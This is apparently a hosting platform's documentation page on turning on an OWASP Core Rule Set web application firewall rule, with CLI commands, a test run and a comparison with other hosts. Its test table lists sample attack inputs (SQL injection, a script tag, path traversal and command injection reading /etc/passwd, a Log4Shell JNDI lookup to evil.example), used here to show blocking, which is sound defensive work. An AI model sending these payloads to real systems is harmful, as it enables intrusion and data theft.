**Gregale can check every request to your API against the OWASP Core Rule
Set at its gateway and answer attacks with 403, with one command and no
code or proxy in front.** A `waf` edge rule scores the URL, query and
headers for SQL injection, cross-site scripting, path traversal, command
injection, remote file inclusion, scanners and header injection. A refused
request never reaches your code. Rules start in `observe`, so you can find
false positives before you block anything. WAF rules are on Pro ($30 a
month) and Scale. This page shows the commands, a production run against a
Node.js API, and what Vercel, Cloudflare, Render, Railway, Fly.io, Heroku
and Cloud Run offer.

## Turn it on in observe mode

```sh
gregale edge rule create --app my-api --kind waf --match-host @app
```

A `waf` rule covers every path (`/**`) unless you pass `--match-path`, and
starts in `observe`: requests go through, and detections are sampled and
reported. Leave it on with real traffic for a few days, then group what it
found by CRS rule and path:

```sh
gregale edge rule waf-review --app my-api --since 7d
```

Each row names the CRS rule ID, its category (`sqli`, `xss`, `lfi`, `rce`,
`scanner`, `protocol` …), the path and how many clients triggered it, with
an assessment such as `likely_attack` and an example request ID for
`gregale edge rule events`.

## Exclude false positives, then block

If a rule fires on legitimate requests, for example a search box that
accepts SQL-like text, take that CRS rule out of the score:

```sh
gregale edge rule waf-exclude RULE_ID --add 942100
```

An exclusion removes that one rule's score. Other rules can still flag the
same request. Then switch modes:

```sh
gregale edge rule update RULE_ID --app my-api --kind waf --waf-mode warn
gregale edge rule update RULE_ID --app my-api --kind waf --waf-mode block
```

| Mode      | What a detection does                                                    |
| --------- | ------------------------------------------------------------------------ |
| `observe` | Nothing in the request path; sampled requests are scored and reported    |
| `warn`    | The request goes through with `X-WAF-Warning: <rule id>` on the response |
| `block`   | Gregale answers 403 `waf_blocked`; the request never reaches your app    |

`gregale edge rule summary --app my-api` shows how many requests each rule
refused, by category and CRS rule. `--waf-anomaly-threshold` (default 5)
sets the score that counts as a detection, and `--waf-graphql-paths` names
GraphQL endpoints besides `/graphql` and `/api/graphql`.

## What block checks

- **URL, query and headers, on every request.** `warn` and `block` check
  them in the request path at paranoia level 1, with about 1 ms of CPU per
  matched request.
- **Request bodies.** As in-path body checks reach your account, `block`
  also checks the first 12 JSON values or form fields within the first
  2 KiB of the body. Until then, bodies are checked after the request is
  served, on a sample, and body detections are reported but not blocked.
  Either way, keep parameterized queries and output encoding in your app,
  and declare body shapes with a `validate` rule.
- **Very long input.** A URL over 8 KiB, a header value over 4 KiB or more
  than 16 KiB of headers counts as a detection without being scored, so an
  attacker can't pad a request past the checks. Keep `observe` on paths
  that legitimately receive larger input.
- **Unusual methods.** Methods other than GET, HEAD, POST, OPTIONS, PUT,
  PATCH and DELETE (WebDAV's `PROPFIND`, for example) score as CRS rule 911100. Exclude it if your app uses them.

The rule works the same on `*.gregale.app` and on your custom domains.

## Verified on Gregale, December 9, 2026

The test deployed a Node.js echo API on a Scale account. It created a
`waf` rule in `block` mode with the command above (plus
`--waf-mode block`) and sent these requests from a connection in Turkey:

| Request                                                 | Result            |
| ------------------------------------------------------- | ----------------- |
| `GET /search?q=shoes`                                   | 200 from the app  |
| `GET /search?q=1' OR '1'='1`                            | 403 `waf_blocked` |
| `GET /items?id=1 UNION SELECT password FROM users`      | 403               |
| `GET /search?q=<script>alert(1)</script>`               | 403               |
| `GET /download?file=../../../../etc/passwd`             | 403               |
| `GET /ping?host=127.0.0.1;cat /etc/passwd`              | 403               |
| `User-Agent: ${jndi:ldap://evil.example/a}` (Log4Shell) | 403               |
| `User-Agent: sqlmap/1.7`                                | 403               |
| `POST /login` with `{"user":"admin' OR 1=1--"}` as JSON | 403               |
| `PROPFIND /`                                            | 403 (CRS 911100)  |

Each refusal came from the gateway as an RFC 7807 body, not from the app:

```json
{
  "title": "Request blocked",
  "status": 403,
  "code": "waf_blocked",
  "detail": "blocked by edge rule 2c394a4b-… (kind=waf)"
}
```

- **Summary.** `gregale edge rule summary` reported 9 blocked in-path, in
  the categories `rce 3, sqli 3, lfi 2, generic 1, scanner 1, xss 1`, with
  the CRS rules that fired (942100, 930120, 932160 …).
- **Modes.** Switched to `observe`, the SQL injection request got 200.
  Switched to `warn`, it got 200 with `X-WAF-Warning` naming the rule.
- **Exclusion.** With 942100 excluded and the rule back in `block`, the
  same request still got 403, because other SQL injection rules (942190,
  942270 …) also scored it.
- **Clean-up.** The rule and the app were deleted afterwards.

The JSON body, Log4Shell and `PROPFIND` refusals depend on in-path body
checks and strict inspection, which reach accounts one by one. On an
account that doesn't have them yet, those requests are reported instead of
refused.

## How other hosts compare

Checked on each host's own pages on December 9, 2026:

| Host       | OWASP rules in front of an app                                                                                          |
| ---------- | ----------------------------------------------------------------------------------------------------------------------- |
| Gregale    | `waf` edge rule with the OWASP Core Rule Set; `observe`, `warn`, `block`; Pro and Scale                                 |
| Vercel     | OWASP core ruleset in the Vercel WAF on Enterprise, and on Pro only for a Priority project                              |
| Cloudflare | Cloudflare OWASP Core Ruleset on Pro, Business and Enterprise, not Free; covers only traffic through Cloudflare's proxy |
| Cloud Run  | Cloud Armor's preconfigured WAF rules (CRS 4.22), through a load balancer in front of the service                       |
| Railway    | Its WAF is Under Attack Mode, a browser check that turns away non-browser clients, so not for an API                    |
| Render     | Automatic DDoS protection; no WAF rules you configure (a request for them is on Render's feedback board)                |
| Heroku     | No configurable firewall for individual apps; the Expedited WAF add-on                                                  |
| Fly.io     | No built-in WAF; run one yourself or put a service in front                                                             |

Cloudflare in front of another host only protects requests that go through
its proxy, so the origin also has to refuse direct traffic. A Gregale rule
runs at the platform's own gateway, in front of every request to the app.

## Limits

- WAF rules are on Pro and Scale. On Free and Hobby, `geo` rules (every
  plan) and `ip` rules (Hobby) still refuse traffic at the gateway.
- A `waf` rule counts toward the app's edge rules: 100 on Pro, 500 on
  Scale.
- A WAF doesn't replace input handling in your code. Attacks in body fields
  past the twelfth, in compressed bodies, in gRPC streams or in WebSocket
  upgrades are sampled and reported, not blocked.

[gregale-dev/edge-waf-rate-limit-starter](https://github.com/gregale-dev/edge-waf-rate-limit-starter)
is a starter app with a WAF rule, a bot challenge and rate limits.

## Sources

Gregale facts come from the production run above, `gregale edge rule` help
in CLI rc.398 and the [security docs](/docs/security#web-application-firewall).
Other hosts, checked December 9, 2026:
[Vercel WAF managed rulesets](https://vercel.com/docs/vercel-firewall/vercel-waf/managed-rulesets),
[Cloudflare managed rules](https://developers.cloudflare.com/waf/managed-rules/),
[Cloud Armor preconfigured WAF rules](https://docs.cloud.google.com/armor/docs/waf-rules),
[Cloud Run with Cloud Armor](https://docs.cloud.google.com/run/docs/securing/cloud-armor),
[Railway WAF](https://docs.railway.com/networking/waf),
[Render DDoS protection](https://render.com/articles/how-render-handles-ddos-attacks),
[Render WAF feature request](https://feedback.render.com/features/p/web-application-firewall),
[Heroku: does Heroku offer a WAF?](https://help.heroku.com/UEYQT73U/does-heroku-offer-a-web-application-firewall-waf),
[Fly.io: IDS/IPS, WAFs and Fly.io](https://community.fly.io/t/ids-ips-wafs-and-fly-io/19864).
